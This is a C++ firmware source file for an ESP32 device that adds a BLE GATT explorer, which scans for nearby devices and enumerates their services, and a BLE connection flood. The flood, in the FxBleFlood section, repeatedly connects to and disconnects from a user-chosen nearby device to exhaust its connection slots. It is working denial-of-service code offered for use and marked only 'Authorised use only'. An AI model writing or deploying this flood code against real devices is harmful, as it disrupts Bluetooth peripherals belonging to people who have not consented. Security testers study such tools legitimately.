// fx_ble.cpp — extra BLE features (DEMRCAN2), native feature-screen style.
//   • FxGatt      : GATT Explorer — scan, connect, enumerate services/chars
//   • FxBleFlood  : BLE connection flood (GATT DoS) against a chosen device
// Uses the on-board ESP32 BLE (NimBLE) — no external module. Authorised use only.
//
// NOTE: written for NimBLE-Arduino 1.4.x (same stack blespam.cpp uses). If the
// installed NimBLE is 2.x, the getServices()/getDevice() calls may need tweaks.

#include "config.h"
#include "icon.h"
#include "shared.h"
#include "fxui.h"
#include <NimBLEDevice.h>

#define C_BG   BLACK
#define C_TXT  UI_TEXT
#define C_GRN  GREEN
#define C_ORA  ORANGE
#define C_RED  RED
#define C_GRY  GRAY

namespace {
struct BleDev { uint8_t mac[6]; uint8_t type; char name[24]; int rssi; };
const int FXB_MAX = 20;
BleDev fxbList[FXB_MAX];
int    fxbN = 0;

void bleEnsureInit() {
  if (!NimBLEDevice::getInitialized()) {
    NimBLEDevice::init("DIV");
    NimBLEDevice::setPower(ESP_PWR_LVL_P9);
  }
}

// shared BLE scan -> fill fxbList
void bleScan(int seconds) {
  bleEnsureInit();
  NimBLEScan* s = NimBLEDevice::getScan();
  s->setActiveScan(true);
  s->setInterval(80);
  s->setWindow(60);
  NimBLEScanResults r = s->start(seconds, false);
  fxbN = 0;
  for (int i = 0; i < r.getCount() && fxbN < FXB_MAX; i++) {
    NimBLEAdvertisedDevice d = r.getDevice(i);
    NimBLEAddress a = d.getAddress();
    memcpy(fxbList[fxbN].mac, a.getNative(), 6);
    fxbList[fxbN].type = a.getType();
    std::string nm = d.getName();
    if (nm.empty()) nm = "<no name>";
    strncpy(fxbList[fxbN].name, nm.c_str(), 23);
    fxbList[fxbN].name[23] = 0;
    fxbList[fxbN].rssi = d.getRSSI();
    fxbN++;
  }
  s->clearResults();
}

void macStr6(const uint8_t* m, char* out) {
  snprintf(out, 18, "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
}

// picker shared by both features; returns selected index or -1 while browsing.
// drives cursor/view via refs. Returns true when RIGHT pressed (pick).
bool drawPicker(const char* title, int& cursor, int& viewTop, bool& exitReq) {
  Fx::header(title, true, C_GRN);
  const int rowH = 22, top = 66;
  int rows = (Fx::bottom() - top) / rowH; if (rows < 1) rows = 1;
  if (fxbN == 0) {
    Fx::centerText("no devices - Back", top + 10, C_ORA);
    Fx::nav(nullptr, nullptr, "Exit", nullptr, nullptr);
    return false;
  }
  if (cursor < viewTop) viewTop = cursor;
  if (cursor >= viewTop + rows) viewTop = cursor - rows + 1;
  tft.setTextFont(1); tft.setTextSize(1);
  for (int r = 0; r < rows; r++) {
    int i = viewTop + r, y = top + r * rowH;
    tft.fillRect(0, y, 240, rowH, C_BG);
    if (i >= fxbN) continue;
    bool sel = (i == cursor);
    char nm[14]; strncpy(nm, fxbList[i].name, 13); nm[13] = 0;
    char buf[48];
    snprintf(buf, sizeof(buf), "%02d:%-13s %3d", i + 1, nm, fxbList[i].rssi);
    tft.setCursor(2, y);  tft.setTextColor(sel ? C_ORA : C_BG, C_BG); tft.print(sel ? ">" : " ");
    tft.setCursor(10, y); tft.setTextColor(sel ? C_ORA : C_TXT, C_BG); tft.print(buf);
  }
  Fx::nav(nullptr, "Down", "Exit", "Up", "Select");
  return false;
}
}  // namespace

// ════════════════════════ GATT Explorer ════════════════════════
// Shared boxed chrome for the terminal-style BLE screens (Status + Activity panels),
// matching the nRF / SubGHz / WiFi look. Returns the log top Y.
static int bleFrame(const char* title, const char* mode, uint16_t col) {
  Fx::header(title, false, col);
  Fx::panel("Status", 4, 56, 232, 26, C_GRY);    // below the header title (y44)
  Fx::kv("Target", mode ? mode : "-", 68, C_GRY, C_ORA);
  int top = 90;
  Fx::panel("Activity", 4, top, 232, Fx::bottom() - top - 4, C_GRY);
  Fx::termReset(top + 12);
  return top + 12;
}

namespace FxGatt {
enum State { ST_SCAN, ST_PICK, ST_CONN };
static State st = ST_SCAN;
static int cursor = 0, viewTop = 0;
static bool needList = true;

static void doConnect() {
  char mc[18]; macStr6(fxbList[cursor].mac, mc);
  bleFrame("GATT Explorer", fxbList[cursor].name, C_GRN);
  Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
  Fx::termLine(String("[*] connecting ") + mc, C_GRY);

  NimBLEClient* cl = NimBLEDevice::createClient();
  NimBLEAddress addr(fxbList[cursor].mac, fxbList[cursor].type);
  if (!cl->connect(addr)) {
    Fx::termLine("[-] connect failed", C_RED);
    NimBLEDevice::deleteClient(cl);
    return;
  }
  Fx::termLine("[+] connected, reading GATT", C_GRN);
  std::vector<NimBLERemoteService*>* svcs = cl->getServices(true);
  if (svcs) {
    for (auto* sv : *svcs) {
      Fx::termLine(String("S ") + sv->getUUID().toString().c_str(), C_ORA);
      std::vector<NimBLERemoteCharacteristic*>* chs = sv->getCharacteristics(true);
      if (chs) {
        for (auto* ch : *chs) {
          String props = "";
          if (ch->canRead())  props += "R";
          if (ch->canWrite()) props += "W";
          if (ch->canNotify())props += "N";
          Fx::termLine(String(" c ") + ch->getUUID().toString().c_str() + " [" + props + "]", C_TXT);
        }
      }
    }
  }
  Fx::termLine("[*] done. LEFT=back", C_GRY);
  cl->disconnect();
  NimBLEDevice::deleteClient(cl);
}

void setup() { st = ST_SCAN; cursor = 0; viewTop = 0; needList = true;
  feature_exit_requested = false; setTouchButtonInputEnabled(true); bleEnsureInit(); }

void loop() {
  maintainTouchNavBar();
  switch (st) {
    case ST_SCAN: {
      Fx::header("GATT Explorer", false, C_GRN);
      Fx::centerText("scanning BLE...", 120, C_TXT);
      Fx::nav(nullptr, nullptr, "Exit", nullptr, nullptr);
      bleScan(4);
      cursor = 0; viewTop = 0; st = ST_PICK; needList = true;
      break;
    }
    case ST_PICK:
      if (needList) { drawPicker("BLE devices:", cursor, viewTop, feature_exit_requested); needList = false; }
      if (isButtonPressedEdge(BTN_UP))    { if (cursor > 0) { cursor--; needList = true; } }
      if (isButtonPressedEdge(BTN_DOWN))  { if (cursor < fxbN - 1) { cursor++; needList = true; } }
      if (isButtonPressedEdge(BTN_RIGHT)) { if (fxbN > 0) { st = ST_CONN; doConnect(); } }
      if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
      delay(15);
      break;
    case ST_CONN:
      if (isButtonPressedEdge(BTN_LEFT)) { st = ST_PICK; needList = true; }
      if (featureExitButtonPressed())    feature_exit_requested = true;
      delay(15);
      break;
  }
}

void exit() { /* leave NimBLE up (shared) */ }
}  // namespace FxGatt

// ════════════════════════ BLE Connection Flood ════════════════════════
namespace FxBleFlood {
enum State { ST_SCAN, ST_PICK, ST_RUN };
static State st = ST_SCAN;
static int cursor = 0, viewTop = 0;
static bool needList = true, runFrame = false;
static uint32_t attempts = 0, oks = 0, lastLog = 0;
static uint8_t vmac[6]; static uint8_t vtype = 0; static char vname[24];

void setup() { st = ST_SCAN; cursor = 0; viewTop = 0; needList = true;
  feature_exit_requested = false; setTouchButtonInputEnabled(true); bleEnsureInit(); }

void loop() {
  maintainTouchNavBar();
  switch (st) {
    case ST_SCAN: {
      Fx::header("BLE Conn Flood", false, C_GRN);
      Fx::centerText("scanning BLE...", 120, C_TXT);
      Fx::nav(nullptr, nullptr, "Exit", nullptr, nullptr);
      bleScan(4);
      cursor = 0; viewTop = 0; st = ST_PICK; needList = true;
      break;
    }
    case ST_PICK:
      if (needList) { drawPicker("Flood target:", cursor, viewTop, feature_exit_requested); needList = false; }
      if (isButtonPressedEdge(BTN_UP))    { if (cursor > 0) { cursor--; needList = true; } }
      if (isButtonPressedEdge(BTN_DOWN))  { if (cursor < fxbN - 1) { cursor++; needList = true; } }
      if (isButtonPressedEdge(BTN_RIGHT)) {
        if (fxbN > 0) {
          memcpy(vmac, fxbList[cursor].mac, 6); vtype = fxbList[cursor].type;
          strncpy(vname, fxbList[cursor].name, 23); vname[23] = 0;
          attempts = oks = 0; runFrame = false; lastLog = 0; st = ST_RUN;
        }
      }
      if (isButtonPressedEdge(BTN_LEFT) || featureExitButtonPressed()) feature_exit_requested = true;
      delay(15);
      break;
    case ST_RUN: {
      if (!runFrame) {
        bleFrame("BLE Conn Flood", vname, C_RED);
        Fx::nav("Back", nullptr, "Exit", nullptr, nullptr);
        runFrame = true;
      }
      // hammer connect/disconnect to exhaust the target's link slots
      NimBLEClient* cl = NimBLEDevice::createClient();
      cl->setConnectTimeout(2);
      NimBLEAddress addr(vmac, vtype);
      attempts++;
      bool ok = cl->connect(addr, false);
      if (ok) { oks++; cl->disconnect(); }
      NimBLEDevice::deleteClient(cl);
      if (millis() - lastLog > 250) {
        char l[40];
        snprintf(l, sizeof(l), "[>] try %lu  ok %lu", (unsigned long)attempts, (unsigned long)oks);
        Fx::termLine(l, ok ? C_GRN : C_RED);
        lastLog = millis();
      }
      if (isButtonPressedEdge(BTN_LEFT)) { st = ST_PICK; needList = true; }
      if (featureExitButtonPressed())    feature_exit_requested = true;
      delay(5);
      break;
    }
  }
}

void exit() { /* leave NimBLE up */ }
}  // namespace FxBleFlood
